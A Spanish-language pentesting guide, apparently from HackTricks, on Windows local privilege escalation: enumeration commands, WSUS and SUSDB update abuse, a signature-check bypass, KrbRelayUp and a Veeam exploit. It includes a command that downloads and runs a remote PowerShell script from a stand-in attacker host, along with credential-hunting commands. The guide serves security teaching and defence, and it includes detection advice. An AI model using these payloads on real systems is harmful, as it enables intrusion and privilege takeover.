# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Escalada de privilegios locales en Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**La mejor herramienta para buscar vectores de escalada de privilegios locales en Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Esta página reúne una metodología general para la escalada de privilegios en Windows, basada en varias guías fundamentales.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Su flujo práctico de enumeración también se basa en talleres y listas de comprobación de la comunidad.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> El material histórico sobre ataques incluye la presentación de DerbyCon sobre la escalada de privilegios en Windows.<sup>[[5]](#references)</sup>

Para una revisión concisa, consulta la [lista de comprobación para la escalada de privilegios locales](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Fundamentos de Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Tokens de acceso

**Si no sabes qué son los tokens de acceso de Windows, lee la siguiente página antes de continuar:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL: DACL/SACL/ACE

**Consulta la siguiente página para obtener más información sobre las ACL: DACL/SACL/ACE:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Niveles de integridad

**Si no sabes qué son los niveles de integridad en Windows, lee la siguiente página antes de continuar:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Controles de seguridad de Windows

En Windows hay distintos elementos que podrían **impedirte enumerar el sistema**, ejecutar archivos ejecutables o incluso **detectar tus actividades**. Deberías **leer** la siguiente **página** y **enumerar** todos estos **mecanismos** de **defensa** antes de comenzar la enumeración para la escalada de privilegios:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

El acceso físico también puede convertir una edición sin conexión de la NVRAM de UEFI en una cadena de DMA previo al arranque y modificación de memoria de Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Protección de administrador / elevación silenciosa de UIAccess

Se puede abusar de los procesos UIAccess iniciados mediante `RAiLaunchAdminProcess` para alcanzar un IL alto sin avisos cuando se omiten las comprobaciones de ruta segura de AppInfo. Consulta aquí el flujo de trabajo específico para eludir UIAccess/Protección de administrador:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Se puede abusar de la propagación del registro de accesibilidad del Escritorio seguro para escribir cualquier valor en el registro como SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Las versiones recientes de Windows también incorporaron una vía de escalada local de privilegios mediante **SMB en un puerto arbitrario** , en la que se refleja una autenticación NTLM local con privilegios a través de una conexión TCP SMB reutilizada:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Información del sistema

Para obtener un inventario local desde una sesión de PowerShell existente, consulta [Enumeración de Windows con .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Estos ejemplos complementan las comprobaciones siguientes sin iniciar ejecutables de enumeración independientes.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumeración de información de la versión

Comprueba si la versión de Windows tiene vulnerabilidades conocidas (comprueba también las actualizaciones aplicadas).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Exploits por versión

Este [sitio](https://msrc.microsoft.com/update-guide/vulnerability) es útil para buscar información detallada sobre vulnerabilidades de seguridad de Microsoft. Esta base de datos contiene más de 4.700 vulnerabilidades de seguridad, lo que pone de manifiesto la **enorme superficie de ataque** que presenta un entorno Windows.

**En el sistema**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas incluye watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite): inventaría la compilación del sistema operativo, las actualizaciones instaladas y posibles avisos pertinentes; verifica el producto exacto y las actualizaciones posteriores que las sustituyen antes de considerar que un resultado es aplicable.

Para un exploit local específico de una versión, comprueba la **arquitectura del proceso en ejecución** , así como la arquitectura del sistema operativo. En Windows de 64 bits, un proceso de 32 bits está sujeto a la [redirección del sistema de archivos WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` suele resolverse como el directorio del sistema de 32 bits, mientras que `%windir%\Sysnative` permite que ese proceso acceda al directorio nativo del sistema. El alias no está disponible para un proceso de 64 bits. Una compilación del sistema operativo o una posible KB faltante no demuestra que el sistema sea explotable; compara la compilación en ejecución, la actualización instalada o posterior que la sustituye, la arquitectura del proceso, y los requisitos previos del exploit con el [boletín de seguridad de Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) correspondiente al problema concreto.

Para ver un ejemplo de corrupción de memoria en un servicio, consulta los [desplazamientos del búfer circular de memoria compartida MIDI controlados por el cliente](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Los desplazamientos de pila publicados solo se aplican a la compilación probada; obtener `LOCAL SERVICE` es distinto del paso posterior [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) para obtener `SYSTEM`.<sup>[[44]](#references)</sup>

**Localmente, con información del sistema**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Repositorios de exploits en GitHub:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Entorno

¿Hay credenciales o información jugosa guardada en las variables de entorno?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Historial de PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Un [perfil de PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) modificable constituye una vía independiente para ejecutar código al inicio; comprueba si un usuario con más privilegios carga realmente ese perfil antes de considerarlo una vía de escalada.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Archivos de transcripción de PowerShell

Puedes aprender a activarlo en [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` es solo un ejemplo. La [directiva de transcripción de PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) normalmente guarda los archivos en la carpeta Documentos de cada usuario, pero una configuración de `OutputDirectory` o `Start-Transcript -OutputDirectory` puede redirigir los archivos a una carpeta compartida u oculta. Comprueba la ruta de salida efectiva y la ACL del archivo antes de revisar una transcripción: puede contener argumentos y resultados de comandos, incluidas credenciales. Una transcripción legible solo constituye una pista si su contenido revela una identidad utilizable con privilegios superiores y dicha identidad puede iniciar sesión en el contexto pertinente.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Registro de módulos de PowerShell

Se registran los detalles de las ejecuciones de canalizaciones de PowerShell, incluidos los comandos ejecutados, las invocaciones de comandos y partes de los scripts. Sin embargo, es posible que no se capturen todos los detalles de ejecución ni los resultados de salida.

Para habilitarlo, sigue las instrucciones de la sección «Archivos de transcripción» de la documentación y elige **«Registro de módulos»** en lugar de **«Transcripción de PowerShell»**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Para ver los últimos 15 eventos de los registros de PowerShell, puedes ejecutar:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Registro de bloques de script**

Se captura un registro completo de la actividad y de todo el contenido de la ejecución del script, lo que garantiza que cada bloque de código quede documentado mientras se ejecuta. Este proceso conserva un registro de auditoría exhaustivo de cada actividad, útil para el análisis forense y el análisis de comportamientos maliciosos. Al documentar toda la actividad en el momento de la ejecución, se obtiene información detallada sobre el proceso.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Los eventos de registro de bloques de script se encuentran en el Visor de eventos de Windows, en la ruta: **Registros de aplicaciones y servicios > Microsoft > Windows > PowerShell > Operativo**.\
Para ver los últimos 20 eventos, puedes usar:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Configuración de Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Unidades

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Las indicaciones anteriores resumían el riesgo de la siguiente manera:

Puedes comprometer el sistema si las actualizaciones no se solicitan mediante http**S** , sino mediante http.

Un punto de conexión WSUS HTTP es una pista para investigar la posible interceptación de metadatos de actualizaciones. La explotación también depende de si el cliente usa ese servidor WSUS, de si un atacante puede interceptar o controlar su tráfico, y de las políticas de confianza e instalación de actualizaciones del cliente. La URL por sí sola no demuestra que sea posible ejecutar código. [Microsoft recomienda TLS para los metadatos de WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Empieza por comprobar si la red usa una actualización WSUS sin SSL, ejecutando lo siguiente en cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

O lo siguiente en PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Si recibes una respuesta como alguna de estas:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Y si `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` o `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` es igual a `1`.

La afirmación original sobre la aplicabilidad era:

Entonces, **es explotable.** Si el último valor del registro es igual a 0, se ignorará la entrada de WSUS.

Cuando `UseWUServer` es `1`, Windows Update utiliza el servicio de intranet configurado. Esto confirma un requisito previo para la vía de interceptación HTTP, pero no demuestra que sea posible interceptar el tráfico, aceptar actualizaciones maliciosas o realizar una instalación con privilegios elevados. Cuando es `0`, esa política no selecciona este endpoint de WSUS configurado.

Para explotar estas vulnerabilidades, puedes usar herramientas como: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus): scripts de explotación armados para ataques de intermediario (MiTM) que inyectan actualizaciones «falsas» en el tráfico de WSUS no protegido por SSL.

Lee la investigación aquí:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Lee el informe completo aquí**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
En esencia, esta es la falla que explota este error:

> Si podemos modificar el proxy del usuario local y Windows Update utiliza el proxy configurado en los ajustes de Internet Explorer, entonces podemos ejecutar [PyWSUS](https://github.com/GoSecure/pywsus) localmente para interceptar nuestro propio tráfico y ejecutar código con privilegios elevados en nuestro activo.
>
> Además, como el servicio WSUS utiliza la configuración del usuario actual, también usará su almacén de certificados. Si generamos un certificado autofirmado para el nombre de host de WSUS y lo añadimos al almacén de certificados del usuario actual, podremos interceptar tanto el tráfico HTTP como el HTTPS de WSUS. WSUS no utiliza mecanismos similares a HSTS para implementar una validación del tipo «confiar en el primer uso» del certificado. Si el certificado presentado es de confianza para el usuario y tiene el nombre de host correcto, el servicio lo aceptará.

Puedes explotar esta vulnerabilidad con la herramienta [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (una vez que se publique).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Actualizaciones controladas por administradores de WSUS

Existe otra vía cuando la identidad actual puede **publicar y aprobar** actualizaciones en un servidor WSUS. Comprueba la pertenencia efectiva al grupo `WSUS Administrators` del servidor y los permisos de WSUS delegados, si los hay; luego identifica el grupo de equipos cliente que recibiría una actualización aprobada. [Microsoft exige privilegios de administrador de WSUS para aprobar actualizaciones](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), y [documenta la relación de confianza para la publicación](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): los clientes deben confiar en el certificado de firma utilizado para el contenido publicado localmente. Confirma que la actualización candidata esté firmada y sea aceptada, que sea aplicable al objetivo y que se instale en un contexto con más privilegios antes de considerarla una vía de escalada. Un valor HTTP de `WUServer` o un nombre de grupo por sí solos no demuestran que se cumplan esas condiciones.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Abuso de actualizaciones personalizadas de SUSDB: cargas útiles sin firmar mediante `.txt`/`.esd`

Este es un fallo de un límite de confianza distinto de la interceptación de una conexión HTTP de WSUS: el requisito previo es tener acceso suficiente a los **procedimientos almacenados de la base de datos de WSUS (`SUSDB`)** para publicar y aprobar una actualización personalizada. Una vía de entrada práctica consiste en retransmitir la cuenta de equipo de un WSUS ascendente a un servidor MSSQL independiente que aloje `SUSDB`; el requisito previo exacto depende de la implementación, así que primero enumera los permisos `EXECUTE` en lugar de dar por sentado que se tienen privilegios de administrador de SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Para la ruta de ataque independiente que retransmite la autenticación de clientes WSUS de HTTP/8530 a LDAP, SMB o AD CS, consulta [Abusar de WSUS HTTP para retransmitir NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Confirmar los derechos de retransmisión a la base de datos externa y de ejecución de procedimientos

En las implementaciones donde WSUS usa un SQL Server externo, comprueba primero si la cuenta del servidor WSUS puede autenticarse en la base de datos y si la retransmisión NTLM llega a ese servicio de escucha. El rol SQL del servidor puede permitir el acceso a procedimientos de publicación de actualizaciones incluso cuando se deniegan las escrituras directas en tablas; que falle `UPDATE` contra `SUSDB` no demuestra que la publicación esté bloqueada. Antes de intentar una actualización personalizada, inspecciona la identidad efectiva, la pertenencia a roles y los permisos sobre procedimientos en una sesión SQL autorizada.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Las definiciones de procedimientos vigentes y el archivo `SoftwareDistributionPackage.xsd` instalado son útiles para reconstruir metadatos de actualización válidos. Tanto el paquete principal como la carga secundaria necesitan `UpdateIdentity` (tipo de fragmento `1`), `LocalizedProperties` (`4`) y `ExtendedProperties` (`2`); captura el ID de revisión local que devuelve cada llamada a `spImportUpdate` y mantén coherentes la relación entre paquetes, los resúmenes criptográficos, el tamaño, la URL del contenido y la revisión. Este es un flujo de publicación con estado, por lo que una única llamada exitosa a un procedimiento almacenado no demuestra que se ejecute en el cliente.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Crear, asignar y aprobar la actualización

El flujo de trabajo de actualización personalizada usa procedimientos legítimos de WSUS como una API de publicación restringida. Las transiciones de estado importantes son:<sup>[[38]](#references)</sup>

| Etapa | Procedimientos almacenados relevantes |
| --- | --- |
| Importar metadatos de actualización | `spImportUpdate` |
| Almacenar fragmentos XML de requisitos previos, propiedades localizadas y propiedades extendidas | `spSaveXMLFragment` |
| Asociar el resumen del contenido con su URL controlada por el atacante | `spSetBatchURL` |
| Enumerar o crear un grupo de equipos y agregar el cliente | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Aprobar la instalación para ese grupo | `spDeployUpdate` con `@actionID = 0` y `@isAssigned = 1` |

El nombre del archivo, los resúmenes criptográficos, el tamaño y el controlador `CommandLineInstallation` deben coincidir en los metadatos y fragmentos importados. Después de asignar la URL del contenido y el grupo de destino, la aprobación final se parece a la siguiente; usa identificadores nuevos de actualización, grupo e implementación, en lugar de reutilizar los GUID del ejemplo.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Elusión de la verificación de firma mediante extensiones

WSUS normalmente rechaza contenido ejecutable arbitrario sin firmar. En `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, sin embargo, la ruta .NET `VerifyFile` establece en false su indicador de comprobación de certificados cuando el nombre del archivo proporcionado termina en `.txt` o `.esd`; A continuación, se omite `CheckCertificateSignature` sin comprobar antes que los bytes sean texto o una imagen ESD legítima. Por lo tanto, un PE sin modificar llamado, por ejemplo, `payload.exe.txt`, puede superar la verificación del contenido y luego ejecutarse mediante el controlador de instalación de línea de comandos de la actualización. Se trata de un error de confusión de políticas y tipos, no de una falsificación de firma.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Preparación y automatización compatibles con BITS

Al llamar a `spDeployUpdate`, WSUS obtiene el contenido registrado. El origen debe cumplir las expectativas HTTP de BITS: no basta con que la URL sea accesible, ya que la transferencia utiliza un flujo inicial de `HEAD`/`GET` y solicitudes de rangos de bytes. Un servidor sin compatibilidad con Range genera un `EventId=364` de sincronización de WSUS que indica que BITS requiere el encabezado de protocolo Range.<sup>[[39]](#references)</sup>

La PoC de investigación [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) genera el SQL necesario para la cadena de importación/fragmento/URL/grupo/implementación, incluye un cliente MSSQL modificado para ejecutarlo y proporciona `BitsWebServer.py` para preparar el contenido. Una invocación mínima para un laboratorio autorizado es:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Ejecución desatendida y persistencia mediante reintentos

La interacción en el cliente depende de la directiva. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, la opción `4 - Auto download and schedule install`, hace que una actualización aprobada se descargue y se instale según la programación configurada, sin que el usuario tenga que seleccionarla manualmente. En las pruebas, una carga útil cuya actualización seguía en estado de error o incompleta volvió a ofrecerse inmediatamente después de que finalizara el proceso de devolución de llamada, por lo que el comportamiento de reintento puede convertirse en persistencia de ejecución recurrente; esto genera ruido porque el cliente muestra un estado de actualización fallida.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Pistas para la detección y el fortalecimiento de la seguridad

Algunas pistas útiles, tanto en el servidor como en el cliente, para detectar esta cadena son:<sup>[[39]](#references)</sup>

- Audite la ejecución en `SUSDB` de `spCreateTargetGroup`, `spSetBatchURL` y `spDeployUpdate`; investigue los nuevos grupos de destino, los orígenes de contenido externos, las cargas útiles de actualización `.txt`/`.esd` y las implementaciones realizadas por entidades inesperadas (en especial, cuentas que no sean de equipo).
- Revise `C:\Program Files\Update Services\LogFiles` en busca de `ContentSyncAgent`, `FileVerified`, el error tipográfico `FileVerficationFailed` y `EventId=364`; correlacione la verificación con la extensión de la carga útil y la firma del contenido, en lugar de confiar en el sufijo.
- Busque instalaciones de Windows Update que fallen y se reintenten repetidamente, así como la ejecución de PE o actividad inesperada de procesos secundarios o de red por parte de contenido con nombres `.txt` o `.esd`.
- Cuando sea compatible, exija la Protección ampliada para la autenticación en el servicio de base de datos y restrinja el acceso de red a la base de datos al servidor WSUS y a los sistemas administrativos autorizados. Minimice y audite los permisos `EXECUTE` en los procedimientos de actualización personalizados.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Actualizadores automáticos de terceros e IPC de agentes (escalada local de privilegios)

Muchos agentes empresariales exponen una superficie de IPC en localhost y un canal de actualización privilegiado. Si se puede manipular el proceso de inscripción para que se conecte a un servidor controlado por un atacante y el actualizador confía en una CA raíz fraudulenta o realiza comprobaciones débiles del firmante, un usuario local puede entregar un MSI malicioso que el servicio SYSTEM instala. Consulta aquí una técnica generalizada (basada en la cadena de Netskope stAgentSvc – CVE-2025-0309):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM mediante TCP 9401)

La descripción original específica de la versión y la nota de reconocimiento eran:

Veeam B&R < `11.0.1.1261` expone un servicio de localhost en **TCP/9401** que procesa mensajes controlados por un atacante, lo que permite ejecutar comandos arbitrarios como **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Reconocimiento**: confirma el puerto de escucha y la versión; por ejemplo, `netstat -ano | findstr 9401` y `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication y Cloud Connect usan un servicio central de copia de seguridad en **TCP/9401 de forma predeterminada**. [El aviso de Veeam](https://www.veeam.com/kb4424) describe la divulgación no autenticada de credenciales cifradas de la base de datos de configuración dentro del perímetro de la red de copia de seguridad; una PoC pública independiente demuestra una vía para ejecutar comandos como **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> El servicio puede enlazarse a interfaces más allá de localhost; por tanto, comprueba su dirección real y el PID.

- **Reconocimiento**: confirma que TCP/9401 corresponde a `Veeam.Backup.Service.exe` y, luego, inspecciona el producto instalado y los metadatos de los parches. `netstat -ano | findstr 9401` y `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` son indicios, no una comprobación completa de los parches.
- **Versiones base corregidas**: Veeam indica que **11a, compilación 11.0.1.1261 P20230227** y **12, compilación 12.0.0.1420 P20230223** son las primeras versiones corregidas; las versiones anteriores están afectadas. El número de versión de cuatro partes, por sí solo, no permite distinguir una compilación base sin parches de un parche posterior para esos mismos números de compilación. Verifica el identificador del parche en el [historial de compilaciones del proveedor](https://www.veeam.com/kb2680) antes de considerar corregida una compilación límite.
- **Explotación**: coloca una PoC como `VeeamHax.exe` junto con las DLL necesarias de Veeam en el mismo directorio y, luego, activa una carga útil de SYSTEM a través del socket local:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

El servicio ejecuta el comando como SYSTEM.

La PoC citada demuestra la ejecución de comandos como SYSTEM cuando se cumplen sus requisitos previos adicionales; el aviso del proveedor describe el problema de divulgación de credenciales.

## KrbRelayUp

La descripción original del entorno predeterminado era:

Existe una vulnerabilidad de **escalada local de privilegios** en entornos de **dominio** de Windows bajo ciertas condiciones. Estas condiciones incluyen entornos en los que **no se aplica la firma LDAP,** los usuarios tienen derechos propios que les permiten configurar la **delegación restringida basada en recursos (RBCD),** y los usuarios pueden crear equipos en el dominio. Es importante señalar que estos **requisitos** se cumplen con la **configuración predeterminada**.

Un ataque de retransmisión Kerberos local puede pasar de un inicio de sesión con privilegios inferiores a una escritura privilegiada en el directorio cuando un servidor COM adecuado se autentica y la entidad retransmitida tiene derechos sobre el objeto de destino. La documentación de [KrbRelay](https://github.com/cube0x0/KrbRelay) describe escrituras LDAP tanto de RBCD como de `msDS-KeyCredentialLink` (credenciales sombra); KrbRelayUp automatiza algunas de estas vías. Una cadena RBCD requiere derechos de delegación y sobre el objeto de destino que sean aplicables, mientras que una cadena de credenciales sombra requiere derechos de escritura en las credenciales de clave y un KDC que admita la vía de autenticación mediante certificado. Ninguna de las dos vías se deriva únicamente de pertenecer al dominio.

Comprueba la política de [firma LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) y [vinculación de canal LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) del controlador de dominio real, la ACL del objeto para la identidad retransmitida y los niveles de autenticación e suplantación de la clase COM seleccionada. El tipo de inicio de sesión y el contexto de credenciales de quien realiza la llamada son importantes: una sesión de WinRM puede comportarse de forma distinta a un inicio de sesión interactivo o con credenciales nuevas. El enrutamiento del firewall/OXID y las actualizaciones instaladas también pueden cambiar el resultado. Considere una directiva permisiva o una ACL coincidente como elementos que deben revisarse; la enumeración pasiva no debe provocar coerción de COM, autenticación de retransmisión ni escrituras en el directorio. Una credencial sombra de una cuenta de máquina puede dar lugar a un ticket de máquina y, solo si esa cuenta tiene los derechos necesarios de replicación del directorio, a una vía DCSync independiente.

Encuentre el **exploit en** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Para obtener más información sobre el flujo del ataque, consulte [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Si** estos dos registros están **habilitados** (el valor es **0x1**), los usuarios de cualquier nivel de privilegio pueden **instalar** (ejecutar) archivos `*.msi` como NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
